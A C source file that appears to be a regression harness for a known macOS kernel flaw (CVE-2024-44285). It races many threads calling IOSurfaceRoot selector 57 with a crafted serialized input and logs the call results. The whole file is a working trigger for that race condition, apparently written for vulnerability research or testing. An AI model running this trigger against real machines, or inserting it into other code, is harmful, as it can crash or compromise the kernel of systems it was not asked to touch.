#define _DARWIN_C_SOURCE
#include <IOKit/IOKitLib.h>
#include <IOKit/IOReturn.h>
#include <errno.h>
#include <fcntl.h>
#include <getopt.h>
#include <inttypes.h>
#include <pthread.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <time.h>
#include <unistd.h>

#define KNOWN_ID "CVE-2024-44285"
#define SELECTOR 57U

typedef struct {
    io_connect_t connection;
    const uint8_t *input;
    size_t input_size;
    uint64_t deadline_ms, iteration_limit;
    atomic_uint_fast64_t reservations, calls, success, bad_argument, other;
    atomic_bool stop;
} state_t;

static uint64_t now_ms(void) {
    struct timespec t;
    clock_gettime(CLOCK_MONOTONIC, &t);
    return (uint64_t)t.tv_sec * 1000 + t.tv_nsec / 1000000;
}

static bool make_dir(const char *path) {
    char copy[1200];
    if (strlen(path) >= sizeof(copy)) return false;
    strcpy(copy, path);
    for (char *p = copy + 1; *p; p++) {
        if (*p != '/') continue;
        *p = 0;
        if (mkdir(copy, 0700) && errno != EEXIST) return false;
        *p = '/';
    }
    return mkdir(copy, 0700) == 0 || errno == EEXIST;
}

static bool write_file(const char *path, const void *bytes, size_t size) {
    int fd = open(path, O_CREAT | O_TRUNC | O_WRONLY, 0600);
    if (fd < 0) return false;
    const uint8_t *p = bytes;
    bool ok = true;
    while (size) {
        ssize_t n = write(fd, p, size);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) { ok = false; break; }
        p += n; size -= (size_t)n;
    }
    if (ok) ok = fsync(fd) == 0;
    if (close(fd)) ok = false;
    return ok;
}

static void *race_call(void *arg) {
    state_t *s = arg;
    while (!atomic_load(&s->stop)) {
        uint64_t attempt = atomic_fetch_add(&s->reservations, 1);
        if (attempt >= s->iteration_limit || now_ms() >= s->deadline_ms) {
            atomic_store(&s->stop, true);
            break;
        }
        kern_return_t kr = IOConnectCallMethod(s->connection, SELECTOR,
            NULL, 0, s->input, s->input_size, NULL, NULL, NULL, NULL);
        atomic_fetch_add(&s->calls, 1);
        if (kr == KERN_SUCCESS) atomic_fetch_add(&s->success, 1);
        else if (kr == kIOReturnBadArgument) atomic_fetch_add(&s->bad_argument, 1);
        else atomic_fetch_add(&s->other, 1);
    }
    return NULL;
}

static bool parse_u64(const char *value, uint64_t *out) {
    if (!value || !*value || *value == '-') return false;
    char *end = NULL;
    errno = 0;
    unsigned long long n = strtoull(value, &end, 10);
    if (errno || *end) return false;
    *out = (uint64_t)n;
    return true;
}

int main(int argc, char **argv) {
    static const uint32_t serialization[] = {
        0x000000d3U, 0x82000001U, 0x89000004U, 0x00414141U
    };
    uint8_t input[12 + sizeof(serialization)] = {0};
    memcpy(input + 12, serialization, sizeof(serialization));
    if (argc == 2 && !strcmp(argv[1], "--selftest")) {
        if (sizeof(input) != 28 || input[12] != 0xd3 || input[20] != 0x04)
            return 1;
        puts("known regression selftest passed");
        return 0;
    }
    const char *workdir = "runs/known/CVE-2024-44285";
    uint64_t duration = 5, iterations = 200000, thread_count = 2;
    static struct option options[] = {
        {"duration", required_argument, 0, 'd'},
        {"iterations", required_argument, 0, 'i'},
        {"threads", required_argument, 0, 't'},
        {"workdir", required_argument, 0, 'w'},
        {0, 0, 0, 0}
    };
    int opt;
    while ((opt = getopt_long(argc, argv, "", options, NULL)) != -1) {
        uint64_t n;
        if (opt == 'w') { workdir = optarg; continue; }
        if (!parse_u64(optarg, &n)) return 2;
        if (opt == 'd') duration = n;
        else if (opt == 'i') iterations = n;
        else if (opt == 't') thread_count = n;
        else return 2;
    }
    if (optind != argc || duration < 1 || duration > 60 || iterations < 1 ||
        iterations > 100000000 || thread_count < 2 || thread_count > 8 ||
        strlen(workdir) > 1000) return 2;
    io_service_t service = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceMatching("IOSurfaceRoot"));
    if (!service) { fprintf(stderr, "IOSurfaceRoot unavailable\n"); return 1; }
    io_connect_t connection = IO_OBJECT_NULL;
    kern_return_t kr = IOServiceOpen(service, mach_task_self(), 0, &connection);
    IOObjectRelease(service);
    if (kr != KERN_SUCCESS) { fprintf(stderr, "IOServiceOpen=0x%x\n", kr); return 1; }
    if (!make_dir(workdir)) { IOServiceClose(connection); return 1; }
    char input_path[1200], marker_path[1200];
    snprintf(input_path, sizeof(input_path), "%s/input.bin", workdir);
    snprintf(marker_path, sizeof(marker_path), "%s/run-start", workdir);
    char marker[1024];
    int length = snprintf(marker, sizeof(marker),
        "class=IOSurfaceRoot\nname=IOSurfaceRoot\ntype=0\nknown_issue_id=" KNOWN_ID
        "\nselector=%u\nduration=%" PRIu64 "\niterations=%" PRIu64
        "\nthreads=%" PRIu64 "\nstarted=%lld\n",
        SELECTOR, duration, iterations, thread_count, (long long)time(NULL));
    if (length < 0 || (size_t)length >= sizeof(marker) ||
        !write_file(input_path, input, sizeof(input)) ||
        !write_file(marker_path, marker, (size_t)length)) {
        IOServiceClose(connection);
        return 1;
    }
    state_t state = {.connection=connection, .input=input, .input_size=sizeof(input),
        .deadline_ms=now_ms() + duration * 1000, .iteration_limit=iterations};
    pthread_t threads[8];
    uint64_t started = now_ms();
    uint32_t launched = 0;
    for (; launched < thread_count; launched++) {
        if (pthread_create(&threads[launched], NULL, race_call, &state)) {
            atomic_store(&state.stop, true);
            break;
        }
    }
    for (uint32_t i = 0; i < launched; i++) pthread_join(threads[i], NULL);
    uint64_t elapsed = now_ms() - started;
    IOServiceClose(connection);
    printf("known_issue=%s selector=%u calls=%" PRIuFAST64 " rate=%.1f/s success=%" PRIuFAST64
        " bad_argument=%" PRIuFAST64 " other=%" PRIuFAST64 " elapsed_ms=%" PRIu64 "\n",
        KNOWN_ID, SELECTOR, atomic_load(&state.calls),
        elapsed ? (double)atomic_load(&state.calls) * 1000 / elapsed : 0,
        atomic_load(&state.success), atomic_load(&state.bad_argument),
        atomic_load(&state.other), elapsed);
    return launched == thread_count ? 0 : 1;
}
